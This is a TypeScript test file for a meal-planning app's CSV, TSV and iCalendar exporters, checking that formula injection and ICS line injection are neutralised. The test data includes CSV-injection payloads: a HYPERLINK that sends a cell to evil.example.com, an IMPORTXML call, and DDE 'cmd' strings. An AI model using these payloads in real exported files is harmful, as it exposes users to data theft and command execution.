import { describe, expect, it } from 'vitest';
import { toCsv, toIcs, toTsv } from './export';

describe('toCsv（RFC 4180）', () => {
  it('行を CRLF、セルをカンマで繋ぐ', () => {
    expect(toCsv([['a', 'b'], ['1', '2']])).toBe('a,b\r\n1,2');
  });

  it('カンマ・引用符・改行を含むセルは " で囲み、内部の " は "" にする', () => {
    expect(toCsv([['a,b', 'c"d', 'e\nf']])).toBe('"a,b","c""d","e\nf"');
  });

  it('境界: 空セル・前後空白・CR単独・"のみ', () => {
    // CR 単独のセルは数式トリガ（先頭 CR）に当たるのでアポストロフィが付く。
    expect(toCsv([['', ' a ', '\r', '"']])).toBe(', a ,"\'\r",""""');
  });
});

// CSV インジェクション（#19 残課題）。同期コードの pull で他端末から入った料理名が
// planRows 経由でこの関数に来るため、「自分が入れた文字列ではない」前提で無害化する。
describe('数式インジェクションの無害化', () => {
  const cellOf = (value: string) => toCsv([[value]]);

  it('= で始まるセルは数式として実行されない形にする', () => {
    expect(cellOf('=1+1')).toBe("'=1+1");
  });

  it('+ - @ TAB CR で始まるセルも同様に無害化する', () => {
    expect(cellOf('+1')).toBe("'+1");
    expect(cellOf('-1+1')).toBe("'-1+1");
    expect(cellOf('@SUM(A1)')).toBe("'@SUM(A1)");
    // TAB は escapeCsvField の引用対象（" , CR LF）に入らないので引用は付かない。CR は付く。
    expect(cellOf('\t=1+1')).toBe("'\t=1+1");
    expect(cellOf('\r=1+1')).toBe('"\'\r=1+1"');
  });

  it('実際の攻撃文字列を実行可能な形で出さない', () => {
    // 他セルの中身を外部へ送る古典的な形。先頭が = のまま出てはいけない。
    for (const attack of [
      '=HYPERLINK("http://evil.example.com?x="&A1,"click")',
      '=cmd|\'/c calc\'!A0',
      '@SUM(1+9)*cmd|\'/c calc\'!A0',
      '=IMPORTXML("http://evil.example.com","//a")',
    ]) {
      const cell = cellOf(attack);
      // RFC 4180 の引用が付く場合があるので、引用符を剥いだ実体で判定する。
      const body = cell.startsWith('"') ? cell.slice(1, -1).replace(/""/g, '"') : cell;
      expect(body.startsWith("'"), `${attack} が無害化されていない`).toBe(true);
      expect(/^[=+\-@\t\r]/.test(body), `${attack} の先頭が実行対象のまま`).toBe(false);
    }
  });

  it('数値は素通しする（表計算で集計できなくなるのを避ける）', () => {
    // SV(つ)・買い物リストの数量が String(number) でこの経路に来る。
    for (const value of ['0', '1', '2.5', '-1', '-0.5']) {
      expect(cellOf(value), `${value} が数値のまま出ていない`).toBe(value);
    }
  });

  it('安全なセルは1文字も変えない', () => {
    for (const value of ['ごはん', '', ' =1+1', 'a=b', 'https://example.com/r', '主菜']) {
      expect(cellOf(value), `${value} を余計に書き換えている`).toBe(value);
    }
  });

  it('無害化と RFC 4180 の引用が両立する', () => {
    // カンマを含むうえ先頭が = のセル。アポストロフィは引用の内側に入る。
    expect(cellOf('=a,b')).toBe('"\'=a,b"');
    expect(cellOf('="x"')).toBe('"\'=""x"""');
  });

  it('TSV も同じく無害化する（貼り付け先も表計算のため）', () => {
    expect(toTsv([['=1+1', 'ごはん']])).toBe("'=1+1\tごはん");
    expect(toTsv([['-1', '2.5']])).toBe('-1\t2.5');
  });

  it('TSV は「無害化してからタブ潰し」の順序である', () => {
    // 逆順（潰してから無害化）だと先頭の TAB/CR が空白になり、トリガに当たらなくなって素通りする。
    // 結果の見た目は似ているが、アポストロフィの有無で判別できる。
    expect(toTsv([['\t=1+1']])).toBe("' =1+1");
    expect(toTsv([['\r=1+1']])).toBe("' =1+1");
  });

  it('先頭 LF も無害化する（CR を危険とした以上 LF を除く理由が無い）', () => {
    expect(cellOf('\n=1+1')).toBe('"\'\n=1+1"');
  });

  it('数量の指数表記は数値のまま出す（String(number) がこの形を作る）', () => {
    // String(-1e-7) === '-1e-7' / String(-1e21) === '-1e+21'
    expect(cellOf(String(-1e-7))).toBe('-1e-7');
    expect(cellOf(String(-1e21))).toBe('-1e+21');
  });
});

describe('toTsv', () => {
  it('行を LF、セルをタブで繋ぐ', () => {
    expect(toTsv([['a', 'b'], ['1', '2']])).toBe('a\tb\n1\t2');
  });

  it('セル内のタブ・改行は空白へ潰す（区切りの破綻を防ぐ）', () => {
    expect(toTsv([['a\tb', 'c\nd']])).toBe('a b\tc d');
  });
});

describe('toIcs（iCalendar・終日予定）', () => {
  const ics = toIcs(
    [{ uid: 'u1', start: '2026-07-01', summary: 'S;1', description: '朝食: ごはん\n夕食: カレー' }],
    '20260701T000000Z',
  );

  it('VCALENDAR/VEVENT の骨格と CRLF 区切り', () => {
    const lines = ics.split('\r\n');
    expect(lines[0]).toBe('BEGIN:VCALENDAR');
    expect(lines).toContain('BEGIN:VEVENT');
    expect(lines).toContain('END:VEVENT');
    expect(lines[lines.length - 1]).toBe('END:VCALENDAR');
  });

  it('終日は DTSTART=当日 / DTEND=翌日、DTSTAMP は注入値', () => {
    expect(ics).toContain('DTSTART;VALUE=DATE:20260701');
    expect(ics).toContain('DTEND;VALUE=DATE:20260702');
    expect(ics).toContain('DTSTAMP:20260701T000000Z');
    expect(ics).toContain('UID:u1');
  });

  it('セミコロン・改行をエスケープする', () => {
    expect(ics).toContain('SUMMARY:S\\;1');
    expect(ics).toContain('DESCRIPTION:朝食: ごはん\\n夕食: カレー');
  });

  it('単独 CR も潰す（行注入を許さない）', () => {
    // unfold を /\r\n|\n|\r/ で行うパーサでは、生の CR が行区切りになりプロパティを注入できる。
    // 料理名は同期の pull 経由で他端末から入り得るので、素の CR を出力に残さない。
    const injected = toIcs(
      [{ uid: 'u1', start: '2026-07-01', summary: 'A\rSUMMARY:B', description: 'C\rEND:VEVENT' }],
      '20260701T000000Z',
    );
    expect(injected).toContain('SUMMARY:A\\nSUMMARY:B');
    // 注入文字列はエスケープされて DESCRIPTION の中身に留まる。**行として**独立していないことを見る
    // （素の文字列一致だと、正規の END:VEVENT 行と区別できない）。
    const lines = injected.split('\r\n');
    expect(lines.filter((line) => line === 'END:VEVENT')).toHaveLength(1);
    expect(lines.filter((line) => line.startsWith('SUMMARY:'))).toHaveLength(1);
  });

  it('CR/LF 以外の制御文字を落とす（取り込めないファイルを書き出さない）', () => {
    // RFC 5545 の TEXT では不許可。1文字あるだけで厳格なパーサはファイル全体を読めなくなる。
    const dirty = toIcs(
      [
        {
          uid: 'u1',
          start: '2026-07-01',
          summary: `A${String.fromCharCode(0x00)}B${String.fromCharCode(0x1f)}C`,
          description: `D	E${String.fromCharCode(0x7f)}F`,
        },
      ],
      '20260701T000000Z',
    );
    expect(dirty).toContain('SUMMARY:ABC');
    expect(dirty).toContain('DESCRIPTION:D EF'); // TAB は空白へ、DEL は除去
    for (const code of [0x00, 0x08, 0x0b, 0x0c, 0x0e, 0x1f, 0x7f]) {
      expect(dirty.includes(String.fromCharCode(code)), `U+${code.toString(16)} が残っている`).toBe(
        false,
      );
    }
  });

  it('UID もエスケープを通す（検証は別モジュール任せにしない）', () => {
    const injected = toIcs(
      [{ uid: 'u1\rX-EVIL:1', start: '2026-07-01', summary: 'S', description: 'D' }],
      '20260701T000000Z',
    );
    expect(injected).not.toContain('\r\nX-EVIL');
    expect(injected).toContain('UID:u1\\nX-EVIL:1');
  });

  it('予定0件でも VCALENDAR の骨格は返す（VEVENT は無し）', () => {
    const empty = toIcs([], '20260101T000000Z');
    expect(empty).toContain('BEGIN:VCALENDAR');
    expect(empty).toContain('END:VCALENDAR');
    expect(empty).not.toContain('BEGIN:VEVENT');
  });

  it('長い行は75オクテット以下に折り畳む（RFC 5545 3.1・マルチバイト境界を割らない）', () => {
    const longIcs = toIcs(
      [{ uid: 'u1', start: '2026-07-01', summary: 'あ'.repeat(100), description: 'い'.repeat(200) }],
      '20260701T000000Z',
    );
    const encoder = new TextEncoder();
    for (const line of longIcs.split('\r\n')) {
      expect(encoder.encode(line).length).toBeLessThanOrEqual(75);
    }
  });
});
